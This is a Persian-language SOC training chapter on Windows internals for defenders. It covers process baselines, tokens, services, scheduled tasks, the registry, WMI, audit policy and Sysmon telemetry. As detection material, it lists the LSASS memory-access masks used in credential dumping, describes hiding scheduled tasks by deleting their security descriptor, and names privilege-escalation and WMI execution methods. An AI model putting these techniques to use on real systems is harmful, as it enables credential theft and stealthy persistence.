# BASE-01 : Windows internals for defenders

> نسخه‌ها در این فصل : Windows 11 24H2 (build 26100) و Windows Server 2022 در نمونه‌ها، Sysmon 15.21 (schema 4.91)، Wazuh 4.14.11، MITRE ATT&CK v20.1.
> هر جا رفتار به نسخه وابسته است، همان‌جا گفته شده.

## 1. هدف فصل

وقتی یک alert روی یک endpoint ویندوزی باز می‌کنید، اولین سؤال این است: «این process طبیعی است یا نه؟»
جواب این سؤال بدون شناخت internals ویندوز فقط حدس است.
در این فصل یاد می‌گیرید process، thread، handle، token، service، scheduled task، registry و WMI را از نگاه یک مدافع ببینید: هر کدام چه ردی در telemetry می‌گذارد.
بعد audit policy و command-line logging را روشن می‌کنید، Sysmon را با یک community config نصب می‌کنید و event 4688 و Sysmon event 1 را کنار هم می‌خوانید.
این دقیقاً کاری است که یک analyst در Tier 1 هنگام triage و در Tier 2 و 3 هنگام investigation و threat hunting هر روز انجام می‌دهد.

## 2. مفاهیم

### 2.1 از یک مثال شروع کنیم

این دو خط را در یک alert می‌بینید:

```text
C:\Windows\System32\svchost.exe -k netsvcs -p -s Schedule      parent: services.exe   user: NT AUTHORITY\SYSTEM
C:\ProgramData\Microsoft\svchost.exe -k netsvcs -p             parent: services.exe   user: NT AUTHORITY\SYSTEM
```

اسم هر دو svchost.exe است.
‏parent هر دو services.exe است.
‏user هر دو SYSTEM است.
‏command line هر دو تقریباً یکی است.
فقط path فرق دارد.
خط دوم یک service مخرب است که خودش را svchost.exe نامیده.
کل این فصل برای این است که این تفاوت را در چند ثانیه ببینید و بدانید برای تأییدش کجا را نگاه کنید.

### 2.2 Process

یک process یک ظرف است: فضای حافظه، یک token امنیتی، یک جدول handle و حداقل یک thread.
خود process کد اجرا نمی‌کند.
‏thread کد اجرا می‌کند.

از نگاه مدافع، هر process این مشخصه‌ها را دارد:

- ‏**Image** : مسیر فایل اجرایی روی دیسک.
  این را kernel از فایل map‌شده می‌گیرد و جعل آن سخت است.
- ‏**Command line** : رشته‌ای که process سازنده هنگام فراخوانی CreateProcess می‌دهد.
  این رشته کاملاً در اختیار سازنده است و می‌تواند دروغ بگوید.
- ‏**PID** : عدد موقت.
  بعد از بسته شدن process دوباره استفاده می‌شود.
- ‏**Parent PID** : PID پروسسی که این process را ساخته، در لحظه ساخت.
  ویندوز بعداً آن را به‌روز نمی‌کند.
- ‏**User و token** : هویت و سطح دسترسی process.
- ‏**Integrity level** : Low، Medium، High یا System.
- ‏**Session** : session 0 برای serviceها، session 1 به بعد برای کاربرانی که login تعاملی دارند.

نکته مهم دربارهٔ parent :
ویندوز فقط PID پدر را نگه می‌دارد، نه یک لینک زنده.
اگر پدر بسته شود، فرزند «یتیم» می‌شود و ابزارها parent را «Non-existent process» نشان می‌دهند.
اگر بعداً process دیگری همان PID را بگیرد، ابزار ساده‌ای که فقط PID را نگاه کند، یک پدر اشتباه نشان می‌دهد.
‏Sysmon برای حل همین مشکل فیلد ProcessGuid و ParentProcessGuid را اضافه می‌کند که یکتا است و reuse نمی‌شود.

### 2.3 زنجیرهٔ boot و پروسس‌های کلیدی

پروسس‌های اصلی ویندوز با یک ترتیب ثابت ساخته می‌شوند.
این ترتیب همان چیزی است که باید حفظ کنید، چون masquerading دقیقاً روی همین اسم‌ها انجام می‌شود.

```mermaid
flowchart TD
    IDLE["System Idle Process (PID 0)"] --> SYS["System (PID 4)"]
    SYS --> SMSS["smss.exe (master)"]
    SMSS --> SMSS0["smss.exe (session 0 copy, exits)"]
    SMSS --> SMSS1["smss.exe (session 1 copy, exits)"]
    SMSS0 --> CSRSS0["csrss.exe (session 0)"]
    SMSS0 --> WININIT["wininit.exe"]
    SMSS1 --> CSRSS1["csrss.exe (session 1)"]
    SMSS1 --> WINLOGON["winlogon.exe"]
    WININIT --> SERVICES["services.exe"]
    WININIT --> LSASS["lsass.exe"]
    SERVICES --> SVCHOST["svchost.exe -k ..."]
    SVCHOST --> WMIPRVSE["WmiPrvSE.exe"]
    SVCHOST --> TASKHOSTW["taskhostw.exe"]
    WINLOGON --> USERINIT["userinit.exe (exits)"]
    USERINIT --> EXPLORER["explorer.exe"]
```

نسخه‌های فرزند smss.exe بعد از ساختن csrss.exe و wininit.exe یا winlogon.exe بسته می‌شوند.
پس csrss.exe و wininit.exe و winlogon.exe در Process Explorer پدر زنده ندارند.
این طبیعی است.
همین‌طور userinit.exe بعد از اجرای explorer.exe بسته می‌شود، پس explorer.exe هم معمولاً پدر زنده ندارد.

جدول زیر baseline شماست.
مسیرها برای ویندوزی است که روی درایو C نصب شده.

| Process | مسیر طبیعی | ‏parent طبیعی | ‏user طبیعی | تعداد | چه چیزی مشکوک است |
|---|---|---|---|---|---|
| System | ندارد (kernel، ntoskrnl.exe) | System Idle Process (PID 0) | SYSTEM | 1، همیشه PID 4 | هر PID غیر از 4 |
| smss.exe | C:\Windows\System32\smss.exe | System (PID 4) | SYSTEM | 1 نسخهٔ دائمی | بیش از یک نسخهٔ دائمی، parent دیگر |
| csrss.exe | C:\Windows\System32\csrss.exe | ‏smss.exe فرزند که بسته شده | SYSTEM | 2 یا بیشتر (هر session یکی) | مسیر دیگر، user غیر SYSTEM |
| wininit.exe | C:\Windows\System32\wininit.exe | ‏smss.exe فرزند که بسته شده | SYSTEM | 1 (session 0) | بیش از یک نسخه |
| winlogon.exe | C:\Windows\System32\winlogon.exe | ‏smss.exe فرزند که بسته شده | SYSTEM | 1 برای هر session تعاملی | ‏parent زنده، مسیر دیگر |
| services.exe | C:\Windows\System32\services.exe | wininit.exe | SYSTEM | 1 | ‏parent غیر wininit.exe، بیش از یک نسخه |
| lsass.exe | C:\Windows\System32\lsass.exe | wininit.exe | SYSTEM | 1 | بیش از یک نسخه، هر child process، دسترسی handle غیرعادی |
| LsaIso.exe | C:\Windows\System32\LsaIso.exe | wininit.exe | SYSTEM | 0 یا 1 (فقط با Credential Guard) | وجود آن بدون Credential Guard |
| svchost.exe | C:\Windows\System32\svchost.exe | services.exe | ‏SYSTEM، LOCAL SERVICE، NETWORK SERVICE، گاهی user وارد شده | زیاد | مسیر دیگر، parent دیگر، نبودن -k |
| userinit.exe | C:\Windows\System32\userinit.exe | winlogon.exe | ‏user وارد شده | معمولاً 0 (بعد از login بسته می‌شود) | زنده ماندن طولانی |
| explorer.exe | C:\Windows\explorer.exe | ‏userinit.exe که بسته شده | ‏user وارد شده | معمولاً 1 برای هر user | مسیر System32، user SYSTEM |
| taskhostw.exe | C:\Windows\System32\taskhostw.exe | ‏svchost.exe (سرویس Schedule) | متغیر | چند | مسیر دیگر |
| RuntimeBroker.exe | C:\Windows\System32\RuntimeBroker.exe | ‏svchost.exe (گروه DcomLaunch) | ‏user وارد شده | چند | ‏parent دیگر |
| WmiPrvSE.exe | C:\Windows\System32\wbem\WmiPrvSE.exe | ‏svchost.exe (گروه DcomLaunch) | ‏NETWORK SERVICE، LOCAL SERVICE یا SYSTEM | 0 تا چند | ‏child processهایی مثل powershell.exe یا cmd.exe |
| conhost.exe | C:\Windows\System32\conhost.exe | خود برنامهٔ console (مثلاً cmd.exe) | همان user برنامهٔ console | چند | ‏parent غیر console |

دربارهٔ svchost.exe در SysWOW64 :
مسیر C:\Windows\SysWOW64\svchost.exe وجود دارد.
در عمل تقریباً هیچ‌وقت اجرای آن را ندیده‌ام.
در detection آن را به‌عنوان مسیر مجاز نگه می‌داریم تا false positive نسازد، ولی اگر اجرا شد ارزش یک نگاه را دارد.

### 2.4 svchost.exe از نزدیک

‏svchost.exe یک host عمومی برای serviceهایی است که به‌صورت DLL نوشته شده‌اند.
‏services.exe آن را با یک گروه اجرا می‌کند : `-k <group>`.
فهرست گروه‌ها در این کلید است:

```text
HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Svchost
```

هر service که داخل svchost اجرا می‌شود، DLL خودش را در این مقدار تعریف می‌کند:

```text
HKLM\SYSTEM\CurrentControlSet\Services\<ServiceName>\Parameters\ServiceDll
```

از Windows 10 نسخهٔ 1703 به بعد، روی سیستمی با رم بیشتر از حدود 3.5 GB، ویندوز بیشتر serviceها را در svchost جداگانه اجرا می‌کند.
در این حالت command line شکل `-k <group> -p -s <ServiceName>` دارد.
روی سیستم کم‌رم، چند service در یک svchost مشترک می‌مانند و `-s` دیده نمی‌شود.
پس تعداد svchostها از یک سیستم به سیستم دیگر خیلی فرق می‌کند و «تعداد زیاد» به‌تنهایی نشانه نیست.

per-user services :
بعضی serviceها، مثل CDPUserSvc یا OneSyncSvc، برای هر user یک نسخه با پسوند تصادفی می‌سازند، مثل `CDPUserSvc_4f2a1`.
‏svchost این serviceها با token همان user اجرا می‌شود، نه SYSTEM.
پس svchost با user عادی همیشه مخرب نیست.
اول -k و -s را ببینید.

### 2.5 Thread و Handle

‏thread واحد اجرای کد است و TID خودش را دارد.
از نگاه مدافع مهم‌ترین چیز دربارهٔ thread این است: آیا یک process داخل process دیگری thread ساخته است؟
این کار (CreateRemoteThread) پایهٔ خیلی از روش‌های process injection است (T1055 Process Injection).
‏Sysmon آن را با event 8 ثبت می‌کند.

‏handle یک ارجاع به یک object در kernel است: process، thread، file، registry key، mutex و غیره.
وقتی process A می‌خواهد حافظهٔ process B را بخواند، اول باید با OpenProcess یک handle با access right مناسب بگیرد.
‏Sysmon event 10 (ProcessAccess) همین لحظه را ثبت می‌کند و مقدار GrantedAccess را نشان می‌دهد.

چند access mask که باید بشناسید:

| GrantedAccess | معنی | کجا مهم است |
|---|---|---|
| 0x1000 | PROCESS_QUERY_LIMITED_INFORMATION | بسیار رایج و معمولاً بی‌خطر |
| 0x0010 | PROCESS_VM_READ | خواندن حافظه |
| 0x1010 | QUERY_LIMITED + VM_READ | الگوی کلاسیک خواندن حافظهٔ lsass.exe (T1003.001 LSASS Memory) |
| 0x1410 | QUERY_INFORMATION + QUERY_LIMITED + VM_READ | الگوی رایج دیگر برای dump حافظه |
| 0x1FFFFF | ‏PROCESS_ALL_ACCESS (Vista به بعد) | دسترسی کامل، روی lsass.exe همیشه ارزش بررسی دارد |

آنتی‌ویروس‌ها و agentهای امنیتی هم با همین maskها به lsass.exe دسترسی می‌گیرند.
پس این event بدون allowlist بسیار نویزی است.
در فصل‌های credential access دوباره سراغش می‌رویم.

### 2.6 Access token و privilege

هر process یک primary token دارد.
‏token جواب این سؤال است: «این process با چه هویتی و چه اختیاراتی کار می‌کند؟»

داخل token این‌ها هست:

- ‏**User SID** : مثلاً S-1-5-18 برای SYSTEM.
- ‏**Group SIDs** : گروه‌هایی که user عضو آن‌هاست.
- ‏**Privileges** : مثل SeDebugPrivilege، با وضعیت Enabled یا Disabled.
- ‏**Integrity level** : به‌صورت SID مثل S-1-16-12288 برای High.
- ‏**Logon ID** : شناسهٔ logon session که token از آن آمده.
  این همان LogonId است که در event 4624 و Sysmon event 1 می‌بینید.

‏thread می‌تواند موقتاً یک impersonation token بگیرد و با هویت دیگری کار کند.
‏serviceهای سرور، مثل file server، مدام این کار را برای clientها می‌کنند.
مهاجم هم از همین مکانیزم برای ارتقای دسترسی استفاده می‌کند (T1134 Access Token Manipulation).

‏SIDها و Logon IDهای ثابت که باید از حفظ باشید:

| Account | SID | Logon ID |
|---|---|---|
| SYSTEM (LocalSystem) | S-1-5-18 | 0x3E7 |
| LOCAL SERVICE | S-1-5-19 | 0x3E5 |
| NETWORK SERVICE | S-1-5-20 | 0x3E4 |

‏Integrity levelها:

| Level | SID | نمونه |
|---|---|---|
| Low | S-1-16-4096 | ‏sandbox مرورگر |
| Medium | S-1-16-8192 | برنامهٔ user عادی |
| High | S-1-16-12288 | برنامه‌ای که با Run as administrator اجرا شده |
| System | S-1-16-16384 | ‏serviceها و پروسس‌های SYSTEM |

‏UAC و split token :
وقتی یک عضو Administrators لاگین می‌کند، دو token می‌گیرد: یک token محدود (Medium) و یک token کامل (High).
برنامه‌ها به‌طور پیش‌فرض با token محدود اجرا می‌شوند.
‏event 4688 این وضعیت را در فیلد TokenElevationType نشان می‌دهد:

| مقدار | نام | معنی واقعی |
|---|---|---|
| %%1936 | Type 1 (Default) | ‏split token وجود ندارد: user عادی، service، حساب Administrator داخلی یا UAC خاموش |
| %%1937 | Type 2 (Full) | برنامه elevated اجرا شده (Run as administrator) |
| %%1938 | Type 3 (Limited) | عضو Administrators، ولی برنامه بدون elevation اجرا شده |

‏Type 1 یعنی «بدون split»، نه «دسترسی کامل».
‏user عادی هم Type 1 می‌گیرد.

‏privilegeهای خطرناک که در investigation زیاد می‌بینید:

| Privilege | چرا مهم است |
|---|---|
| SeDebugPrivilege | باز کردن handle به هر process، از جمله lsass.exe |
| SeImpersonatePrivilege | ‏impersonate کردن tokenهای دیگر؛ پایهٔ خانوادهٔ ابزارهای «Potato» برای رسیدن از service account به SYSTEM |
| SeAssignPrimaryTokenPrivilege | ساختن process با token دیگر |
| ‏SeBackupPrivilege و SeRestorePrivilege | خواندن و نوشتن هر فایل بدون توجه به ACL، مثلاً کپی hive‌های SAM و SYSTEM |
| SeLoadDriverPrivilege | بارگذاری driver در kernel |
| SeTakeOwnershipPrivilege | گرفتن مالکیت هر object |
| SeTcbPrivilege | «بخشی از سیستم‌عامل»؛ تقریباً معادل SYSTEM |

هر وقت یک logon یکی از این privilegeهای حساس را بگیرد، Security event 4672 (Special privileges assigned to new logon) ثبت می‌شود.
روی DC و سرورها، 4672 برای حساب‌های admin طبیعی است.
4672 برای یک حساب کاربری عادی روی workstation طبیعی نیست.

### 2.7 Service

‏service برنامه‌ای است که services.exe (Service Control Manager یا SCM) آن را مدیریت می‌کند.
تعریف هر service در registry است:

```text
HKLM\SYSTEM\CurrentControlSet\Services\<ServiceName>
```

مقدارهای مهم:

| Value | معنی | مقدارهای رایج |
|---|---|---|
| ImagePath | فایل اجرایی و آرگومان‌ها | %SystemRoot%\System32\svchost.exe -k netsvcs -p |
| Start | نوع شروع | ‏0 Boot، 1 System، 2 Automatic، 3 Manual (Demand)، 4 Disabled |
| Type | نوع service | ‏0x10 own process، 0x20 share process، 0x1 kernel driver، 0x2 file system driver |
| ObjectName | حساب اجرا | ‏LocalSystem، NT AUTHORITY\LocalService، NT AUTHORITY\NetworkService |
| Parameters\ServiceDll | ‏DLL برای serviceهای داخل svchost | %SystemRoot%\System32\schedsvc.dll |

ساختن service یکی از رایج‌ترین روش‌های persistence و اجرای remote است (T1543.003 Windows Service و T1569.002 Service Execution).
ردهایی که می‌گذارد:

- **System 7045** : A service was installed in the system.
  همیشه، بدون نیاز به audit policy.
  provider : Service Control Manager.
- **Security 4697** : A service was installed in the system.
  فقط با subcategory «Security System Extension».
- ‏**System 7036** : تغییر وضعیت service (running یا stopped).
  بسیار نویزی.
- ‏**System 7040** : تغییر نوع start.
- ‏**Sysmon 12 و 13** : ساخته شدن کلید و مقدار ImagePath، اگر config شما این کلید را پوشش دهد.
- ‏**Sysmon 1** : اجرای process جدید با ParentImage برابر C:\Windows\System32\services.exe.

### 2.8 Scheduled task

‏scheduled task دومین روش محبوب persistence است (T1053.005 Scheduled Task).
در Windows 10 و 11، سرویس Schedule داخل یک svchost اجرا می‌شود و command line آن معمولاً این است:

```text
C:\Windows\system32\svchost.exe -k netsvcs -p -s Schedule
```

اکشن taskها به‌صورت child همین svchost اجرا می‌شوند (یا داخل taskhostw.exe اگر اکشن یک COM handler باشد).
پس parent یک برنامه که از task اجرا شده، svchost.exe است، نه services.exe.

جاهایی که task ذخیره می‌شود:

| محل | محتوا |
|---|---|
| C:\Windows\System32\Tasks\<TaskPath> | فایل XML کامل task |
| HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\<TaskPath> | مقدارهای Id، Index و SD (security descriptor) |
| HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tasks\{GUID} | ‏Path، Actions، Triggers و تاریخ‌ها |

‏eventها:

| Event | Channel | معنی | پیش‌نیاز |
|---|---|---|---|
| 4698 | Security | ‏task ساخته شد؛ فیلد TaskContent کل XML را دارد | Audit Other Object Access Events |
| 4699 | Security | ‏task حذف شد | همان |
| 4700 و 4701 | Security | ‏task فعال یا غیرفعال شد | همان |
| 4702 | Security | ‏task به‌روزرسانی شد | همان |
| 106 | Microsoft-Windows-TaskScheduler/Operational | ‏task ثبت شد | فعال بودن channel |
| 140 و 141 | Microsoft-Windows-TaskScheduler/Operational | ‏task به‌روزرسانی یا حذف شد | فعال بودن channel |
| 200 و 201 | Microsoft-Windows-TaskScheduler/Operational | اکشن شروع یا تمام شد | فعال بودن channel |

‏channel مربوط به TaskScheduler روی بعضی نسخه‌ها پیش‌فرض خاموش است (در GUI همان گزینهٔ Enable All Tasks History).
روی سیستم خودتان با `wevtutil gl Microsoft-Windows-TaskScheduler/Operational` چک کنید.

hidden task :
اگر مهاجم با دسترسی SYSTEM مقدار SD را از زیر کلید Tree پاک کند، task از خروجی `schtasks /query` و از GUI ناپدید می‌شود ولی اجرا می‌شود.
‏Microsoft این روش را در سال 2022 در گزارش بدافزار Tarrask شرح داد.
ردش: Sysmon event 12 با EventType برابر DeleteValue روی مسیری که به `\TaskCache\Tree\` و `\SD` ختم می‌شود.

### 2.9 Registry

‏registry یک پایگاه دادهٔ سلسله‌مراتبی است.
از نگاه مدافع دو چیز مهم است: کجا ذخیره می‌شود و کدام کلیدها برای persistence استفاده می‌شوند.

| Root key | فایل hive روی دیسک |
|---|---|
| HKLM\SYSTEM | C:\Windows\System32\config\SYSTEM |
| HKLM\SOFTWARE | C:\Windows\System32\config\SOFTWARE |
| HKLM\SAM | C:\Windows\System32\config\SAM |
| HKLM\SECURITY | C:\Windows\System32\config\SECURITY |
| HKU\.DEFAULT | C:\Windows\System32\config\DEFAULT |
| ‏HKCU (یعنی HKU\<SID>) | C:\Users\<user>\NTUSER.DAT |
| HKCU\Software\Classes | C:\Users\<user>\AppData\Local\Microsoft\Windows\UsrClass.dat |

چند نکتهٔ کاربردی:

- ‏**HKCU یک alias است** : در telemetry معمولاً مسیر واقعی را می‌بینید، مثل `HKU\S-1-5-21-...-1105\Software\...`.
  ‏Sysmon آن را به شکل `HKU\<SID>\...` می‌نویسد.
- ‏**CurrentControlSet یک لینک است** : به ControlSet001 یا ControlSet00X اشاره می‌کند.
  در forensic offline باید مقدار Current در `SYSTEM\Select` را بخوانید.
- ‏**LastWriteTime** : فقط کلید زمان آخرین تغییر دارد، نه value.
  این در timeline خیلی به کار می‌آید.

کلیدهای autostart که در این دوره زیاد می‌بینید:

| کلید | ATT&CK |
|---|---|
| ‏HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run و RunOnce | T1547.001 Registry Run Keys / Startup Folder |
| ‏HKCU\Software\Microsoft\Windows\CurrentVersion\Run و RunOnce | T1547.001 |
| HKLM\SYSTEM\CurrentControlSet\Services\<name> | T1543.003 Windows Service |
| ‏HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon (مقدارهای Userinit و Shell) | T1547.004 Winlogon Helper DLL |
| ‏HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\<exe> (مقدار Debugger) | T1546.012 Image File Execution Options Injection |

ثبت تغییر registry در Security log (event 4657) فقط وقتی اتفاق می‌افتد که هم subcategory «Registry» روشن باشد و هم روی همان کلید SACL تعریف شده باشد.
در عمل برای monitoring گسترده از Sysmon event 12، 13 و 14 استفاده می‌کنیم.

### 2.10 WMI

‏WMI (Windows Management Instrumentation) لایهٔ مدیریتی ویندوز است.
شما به‌عنوان admin با آن inventory می‌گیرید.
مهاجم با آن اجرای remote (T1047 Windows Management Instrumentation) و persistence (T1546.003 Windows Management Instrumentation Event Subscription) انجام می‌دهد.

اجزایی که باید بشناسید:

- ‏**Namespace** : مثل root\cimv2 برای کلاس‌های سیستم و root\subscription برای subscriptionهای دائمی.
- **WmiPrvSE.exe** : provider host.
  وقتی یک query یا متد اجرا می‌شود، کار در این process انجام می‌شود.
  پس `wmic process call create` یا Invoke-CimMethod روی Win32_Process باعث می‌شود process جدید با parent برابر WmiPrvSE.exe ساخته شود.
- ‏**Repository** : پایگاه دادهٔ WMI در `C:\Windows\System32\wbem\Repository\` (فایل اصلی OBJECTS.DATA).

‏permanent event subscription سه جزء دارد:

| جزء | کلاس | نقش |
|---|---|---|
| Filter | __EventFilter | یک query که رویداد را تعریف می‌کند (مثلاً «هر 60 ثانیه» یا «بعد از boot») |
| Consumer | ‏CommandLineEventConsumer یا ActiveScriptEventConsumer | کاری که باید انجام شود |
| Binding | __FilterToConsumerBinding | اتصال filter به consumer |

ردهایی که می‌گذارد:

- ‏**Sysmon 19، 20، 21** : WmiEventFilter، WmiEventConsumer و WmiEventConsumerToFilter.
- ‏**Microsoft-Windows-WMI-Activity/Operational 5861** : ثبت یک permanent consumer.
- ‏**Sysmon 1** : اجرای CommandLineEventConsumer معمولاً process جدیدی با parent برابر WmiPrvSE.exe می‌سازد.
  ‏ActiveScriptEventConsumer در scrcons.exe اجرا می‌شود.

### 2.11 Event log channels

ویندوز لاگ‌ها را در channel‌های جدا می‌نویسد.
فایل‌ها در `C:\Windows\System32\winevt\Logs\` با پسوند `.evtx` هستند.

| Channel | چه دارد | نکته |
|---|---|---|
| Security | ‏audit eventها: logon، process creation، service install، task | خواندنش نیاز به admin یا SeSecurityPrivilege دارد. اندازهٔ پیش‌فرض 20 MB است |
| System | ‏eventهای SCM (7045، 7036)، driverها، خطاها | پاک شدن آن event 104 می‌دهد |
| Application | برنامه‌ها، از جمله خطاهای crash | – |
| Microsoft-Windows-Sysmon/Operational | همهٔ eventهای Sysmon | فقط بعد از نصب Sysmon |
| Microsoft-Windows-PowerShell/Operational | ‏4103 (module logging) و 4104 (script block logging) | نیاز به policy |
| Windows PowerShell | 400، 403، 800 | ‏channel قدیمی، هنوز مفید |
| Microsoft-Windows-TaskScheduler/Operational | 106، 140، 141، 200، 201 | گاهی پیش‌فرض خاموش |
| Microsoft-Windows-WMI-Activity/Operational | 5857، 5858، 5860، 5861 | – |
| Microsoft-Windows-Windows Defender/Operational | 1116، 1117 (تشخیص و اقدام) | – |
| ForwardedEvents | ‏eventهای جمع‌شده با WEF | در فصل‌های بعد |

پاک کردن Security log event 1102 می‌سازد (T1685.005 Clear Windows Event Logs).
خاموش کردن یا دستکاری logging هم T1685.001 Disable or Modify Windows Event Log است.
در ATT&CK v19 tactic قدیمی Defense Evasion به دو tactic تقسیم شد: Stealth (TA0005) و Defense Impairment (TA0112).
این دو technique حالا زیر Defense Impairment هستند و T1562 قدیمی revoke شده.
اگر در مقاله‌ها T1070.001 یا T1562.002 دیدید، این‌ها نام‌های نسخه‌های قبل است.

### 2.12 Advanced audit policy

ویندوز دو لایه audit policy دارد:

- ‏**Basic audit policy** : 9 category قدیمی در Local Policies\Audit Policy.
- ‏**Advanced audit policy** : حدود 60 subcategory در Advanced Audit Policy Configuration.

اگر هر دو تنظیم شوند، ممکن است با هم تداخل کنند.
برای همین این گزینه را روشن می‌کنیم:

```text
Audit: Force audit policy subcategory settings (Windows Vista or later) to override audit policy category settings
```

معادل registry آن مقدار `SCENoApplyLegacyAuditPolicy` برابر 1 در `HKLM\SYSTEM\CurrentControlSet\Control\Lsa` است.

‏subcategoryهایی که در این فصل لازم داریم:

| Category | Subcategory | Event IDs | تنظیم |
|---|---|---|---|
| Detailed Tracking | Process Creation | 4688 | Success |
| Detailed Tracking | Process Termination | 4689 | ‏Success (برای timeline، کمی نویزی) |
| System | Security System Extension | 4697 | Success |
| System | Security State Change | 4608، 4616 | Success |
| System | System Integrity | 4612، 5038 و غیره | ‏Success و Failure |
| Object Access | Other Object Access Events | 4698 تا 4702 | ‏Success و Failure |
| Logon/Logoff | Logon | 4624، 4625 | ‏Success و Failure |
| Logon/Logoff | Special Logon | 4672 | Success |
| Policy Change | Audit Policy Change | 4719 | Success |
| Account Management | User Account Management | 4720، 4722، 4724، 4738 و غیره | ‏Success و Failure |
| Account Management | Security Group Management | 4728، 4732، 4756 و غیره | Success |

‏event 4688 به‌تنهایی command line ندارد.
‏command line را باید جداگانه با این policy روشن کنید:

```text
Computer Configuration\Policies\Administrative Templates\System\Audit Process Creation\Include command line in process creation events
```

معادل registry :

```text
HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit
ProcessCreationIncludeCmdLine_Enabled = 1 (REG_DWORD)
```

این policy از Windows 8.1 و Windows Server 2012 R2 به بعد پشتیبانی می‌شود.

**داده حساس** :
‏command line گاهی رمز عبور دارد، مثلاً `net user backup P@ssw0rd /add` یا connection string یک اسکریپت.
وقتی command-line logging روشن شود، این رمزها در Security log و بعد در SIEM ذخیره می‌شوند.
دسترسی به این داده را محدود کنید و با client دربارهٔ آن شفاف باشید.

### 2.13 Sysmon

‏Sysmon (System Monitor) یک driver و service رایگان از Sysinternals است که eventهای غنی‌تر از Security log می‌نویسد.
خروجی آن در channel `Microsoft-Windows-Sysmon/Operational` است.

‏eventهایی که باید بشناسید:

| Event ID | نام | کاربرد اصلی |
|---|---|---|
| 1 | ProcessCreate | ‏process tree، command line، hash، OriginalFileName |
| 2 | FileCreateTime | timestomping |
| 3 | NetworkConnect | اتصال TCP و UDP از process |
| 4 | Sysmon service state changed | توقف یا شروع Sysmon |
| 5 | ProcessTerminate | پایان process |
| 6 | DriverLoad | بارگذاری driver |
| 7 | ImageLoad | بارگذاری DLL (پرحجم) |
| 8 | CreateRemoteThread | injection |
| 9 | RawAccessRead | خواندن مستقیم دیسک |
| 10 | ProcessAccess | باز کردن handle به process دیگر |
| 11 | FileCreate | ساخت فایل |
| 12، 13، 14 | RegistryEvent | ساخت و حذف کلید، تنظیم value، rename |
| 15 | FileCreateStreamHash | ‏ADS، مثل Zone.Identifier |
| 16 | ServiceConfigurationChange | تغییر config خود Sysmon |
| 17، 18 | PipeEvent | ساخت و اتصال named pipe |
| 19، 20، 21 | WmiEvent | WMI event subscription |
| 22 | DNSEvent | ‏DNS query از process |
| 23 | FileDelete | حذف فایل با archive |
| 24 | ClipboardChange | تغییر clipboard |
| 25 | ProcessTampering | ‏process hollowing و herpaderping |
| 26 | FileDeleteDetected | حذف فایل بدون archive |
| 27، 28 | ‏FileBlockExecutable، FileBlockShredding | بلاک کردن نوشتن فایل اجرایی یا shredding |
| 29 | FileExecutableDetected | تشخیص نوشتن فایل اجرایی |
| 255 | Error | خطای Sysmon |

مزیت Sysmon event 1 نسبت به 4688:

- ‏**ProcessGuid و ParentProcessGuid** : شناسهٔ یکتا که مشکل PID reuse را حل می‌کند.
- ‏**Hashes** : hash فایل اجرایی (الگوریتم‌ها را config تعیین می‌کند).
- ‏**OriginalFileName** : نامی که داخل version resource فایل نوشته شده.
  اگر فایل rename شده باشد، این فیلد لو می‌دهد.
- ‏**ParentCommandLine** : command line پدر.
- ‏**IntegrityLevel و User** : مستقیم و خوانا.
- ‏**ParentUser** : در نسخه‌های جدیدتر Sysmon اضافه شده (طبق حافظهٔ من از 13.30 به بعد؛ اگر در خروجی شما نبود، نسخه را چک کنید).

‏Sysmon بدون config تقریباً بی‌فایده است.
‏config تعیین می‌کند چه چیزی include یا exclude شود.
دو community config شناخته‌شده:

| Config | وضعیت | نکته |
|---|---|---|
| olafhartong/sysmon-modular | فعال؛ configهای آماده در Releases منتشر می‌شوند | ‏`sysmonconfig.xml` پروفایل متعادل است و برای Sysmon 15.21 ساخته شده. نسخه‌های 14.16، 13.34 و 12.03 هم دارد |
| SwiftOnSecurity/sysmon-config | آخرین source version 74 در تاریخ 2021-07-08، schema 4.50 | ‏ProcessAccess و ImageLoad در آن عملاً خاموش است. برای یادگیری خوب و خوانا است |

در این فصل sysmon-modular را نصب می‌کنیم.

‏**Sysmon داخلی ویندوز (built-in)** :
از سال 2026، Sysmon به‌صورت optional feature در Windows 11 و Windows Server 2025 هم آمده.
با `Enable-WindowsOptionalFeature -Online -FeatureName Sysmon` فعال می‌شود و eventها در همان مسیر Applications and Services Logs > Microsoft > Windows > Sysmon > Operational نوشته می‌شوند.
‏built-in و standalone نمی‌توانند هم‌زمان نصب باشند.
در این lab از نسخهٔ standalone استفاده می‌کنیم چون روی Windows 10 و Server 2016/2019/2022 هم کار می‌کند.
اگر روی Windows 11 جدید فقط built-in را دارید، config و eventها همان شکل را دارند، ولی جزئیات schema را من روی built-in تست نکرده‌ام.

## 3. SOC in Action

### 3.1 Topology این فصل

‏lab پایه در فصل L1-03 ساخته می‌شود.
اینجا فقط این ماشین‌ها را لازم داریم:

```mermaid
flowchart LR
    subgraph CORP["corp.internal - 10.10.10.0/24"]
        DC01["DC01<br/>10.10.10.10<br/>AD DS, GPMC"]
        WS01["WS01<br/>Windows 11 24H2<br/>Sysmon 15.21 + Wazuh agent"]
        WAZUH["Wazuh manager<br/>10.10.10.50<br/>4.14.x"]
    end
    DC01 -- "GPO: audit policy, command line" --> WS01
    WS01 -- "agent 1514/tcp: Security, System, Sysmon, PowerShell" --> WAZUH
```

حساب‌هایی که در این فصل استفاده می‌کنیم:

- ‏**CORP\m.ahmadi** : user عادی روی WS01، عضو Domain Users.
- ‏**CORP\it.admin** : admin محلی روی WS01 برای مراحل نصب.

اگر در lab شما اسم‌ها فرق دارد، فقط همین دو مقدار را عوض کنید.

مصرف RAM :
‏DC01 حدود 2 تا 3 GB، WS01 حدود 4 GB و Wazuh manager حدود 4 تا 6 GB.
روی سیستم 16 GB کافی است.
‏Security Onion و ماشین attacker را برای این فصل خاموش نگه دارید.

### 3.2 مرحله 1 : خواندن process tree به‌صورت زنده

هدف : baseline بخش 2.3 را روی WS01 با چشم خودتان ببینید.

**ابزار 1 : Process Explorer**

روی WS01 با CORP\it.admin لاگین کنید.
‏Process Explorer را از Sysinternals دانلود کنید (ProcessExplorer.zip از download.sysinternals.com).
